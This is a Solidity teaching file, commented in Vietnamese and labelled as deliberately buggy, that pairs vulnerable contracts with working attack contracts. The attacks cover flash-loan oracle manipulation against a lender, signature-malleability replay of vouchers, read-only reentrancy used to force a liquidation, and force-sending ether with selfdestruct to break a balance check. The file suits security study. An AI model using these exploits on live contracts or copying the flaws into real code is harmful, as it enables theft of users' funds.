// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

// CÁC HỢP ĐỒNG TRONG TỆP NÀY CỐ Ý CÓ LỖI ĐỂ HỌC. KHÔNG TRIỂN KHAI LÊN MẠNG THẬT.

interface ITok {
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface ISan {
    function buy(uint256) external payable returns (uint256);
    function reserves() external view returns (uint256, uint256);
}

/// LỖI: định giá tài sản thế chấp bằng tỷ lệ dự trữ hiện tại của sàn.
contract ChoVay {
    ITok immutable token;
    ISan immutable san;
    mapping(address => uint256) public collateral; // token đã thế chấp
    mapping(address => uint256) public debt;       // wei đã vay

    constructor(ITok t, ISan s) payable { token = t; san = s; }

    function deposit(uint256 v) external {
        collateral[msg.sender] += v;
        require(token.transferFrom(msg.sender, address(this), v));
    }

    function limit(address a) public view returns (uint256) {
        (uint256 eth, uint256 tok) = san.reserves();
        return collateral[a] * eth / tok / 2; // vay tối đa 50% giá trị
    }

    function borrow(uint256 v) external {
        debt[msg.sender] += v;
        require(debt[msg.sender] <= limit(msg.sender), "limit");
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok);
    }
}

/// Cho vay không thế chấp trong phạm vi một giao dịch.
contract VayNhanh {
    constructor() payable {}

    function loan(uint256 v) external {
        uint256 before = address(this).balance;
        DayGia(payable(msg.sender)).onLoan{value: v}();
        require(address(this).balance >= before, "not repaid");
    }

    receive() external payable {}
}

/// Vay nhanh, đẩy giá, thế chấp, vay, trả nợ.
contract DayGia {
    ITok immutable token;
    ISan immutable san;
    ChoVay immutable cv;

    constructor(ITok t, ISan s, ChoVay c) { token = t; san = s; cv = c; }

    function attack(VayNhanh n, uint256 v) external {
        n.loan(v);
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok);
    }

    function onLoan() external payable {
        uint256 got = san.buy{value: msg.value}(0);
        token.approve(address(cv), got);
        cv.deposit(got);
        cv.borrow(cv.limit(address(this)));
        (bool ok, ) = msg.sender.call{value: msg.value}("");
        require(ok);
    }

    receive() external payable {}
}

/// LỖI: đánh dấu phiếu đã dùng theo chữ ký thay vì theo thông điệp.
contract PhieuThuong {
    address immutable signer = msg.sender;
    bool immutable theoThongDiep; // true: bản đã sửa
    mapping(bytes32 => bool) public used;

    constructor(bool b) payable { theoThongDiep = b; }

    function claim(address to, uint256 v, uint256 id, uint8 p, bytes32 r, bytes32 s) external {
        bytes32 h = keccak256(abi.encode(block.chainid, this, to, v, id));
        require(ecrecover(h, p, r, s) == signer, "bad signature");
        bytes32 key = theoThongDiep ? h : keccak256(abi.encode(p, r, s));
        require(!used[key], "used");
        used[key] = true;
        (bool ok, ) = to.call{value: v}("");
        require(ok);
    }
}

/// LỖI: withdraw có khóa, nhưng price() đọc được lúc ETH đã gửi và cổ phần chưa giảm.
contract QuyDoc {
    mapping(address => uint256) public shares;
    uint256 public totalShares;
    bool transient locked;

    function deposit() external payable {
        require(!locked);
        shares[msg.sender] += msg.value; // ví dụ rút gọn: 1 wei đổi 1 cổ phần
        totalShares += msg.value;
    }

    function price() external view returns (uint256) { return address(this).balance * 1e18 / totalShares; }

    function transfer(address to, uint256 v) external {
        require(!locked);
        shares[msg.sender] -= v;
        shares[to] += v;
    }

    function withdraw(uint256 s) external {
        require(!locked);
        locked = true;
        (bool ok, ) = msg.sender.call{value: s * address(this).balance / totalShares}("");
        require(ok);
        shares[msg.sender] -= s;
        totalShares -= s;
        locked = false;
    }
}

/// Bên thứ ba nhận cổ phần của QuyDoc làm thế chấp và thanh lý theo price().
contract ThanhLy {
    QuyDoc immutable quy;
    uint256 public collateral; // cổ phần của người vay
    uint256 public debt;

    constructor(QuyDoc q) { quy = q; }

    function open(uint256 d) external payable { quy.deposit{value: msg.value}(); collateral = msg.value; debt = d; }

    /// Nếu giá trị thế chấp nhỏ hơn 125% nợ, ai cũng trả nợ thay và lấy thế chấp.
    function liquidate() external payable returns (uint256 c) {
        require(collateral * quy.price() / 1e18 * 4 < debt * 5, "healthy");
        require(msg.value == debt);
        c = collateral;
        collateral = 0;
        debt = 0;
        toClaim[msg.sender] += c;
    }

    mapping(address => uint256) public toClaim;

    function claim() external {
        uint256 c = toClaim[msg.sender];
        toClaim[msg.sender] = 0;
        quy.transfer(msg.sender, c);
    }
}

contract DocGiuaChung {
    QuyDoc immutable quy;
    ThanhLy immutable tl;
    uint256 public seen; // giá đọc được trong lúc nhận ETH
    bool on;

    constructor(QuyDoc q, ThanhLy t) { quy = q; tl = t; }

    function attack() external payable {
        uint256 d = tl.debt();
        uint256 v = msg.value - d;
        quy.deposit{value: v}();
        on = true;
        quy.withdraw(v);
        on = false;
        tl.claim();
        quy.withdraw(quy.shares(address(this)));
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {
        if (on) { seen = quy.price(); tl.liquidate{value: tl.debt()}(); }
    }
}

/// LỖI: so sánh bằng với số dư ETH của chính hợp đồng.
contract TroChoi {
    address public winner;

    function play() external payable {
        require(msg.value == 1 ether && address(this).balance <= 7 ether);
        if (address(this).balance == 7 ether) winner = msg.sender;
    }

    function claim() external {
        require(msg.sender == winner);
        (bool ok, ) = winner.call{value: address(this).balance}("");
        require(ok);
    }
}

/// Gửi ETH tới một địa chỉ mà không chạy mã ở đó.
contract EpGui {
    constructor(address payable to) payable { selfdestruct(to); }
}
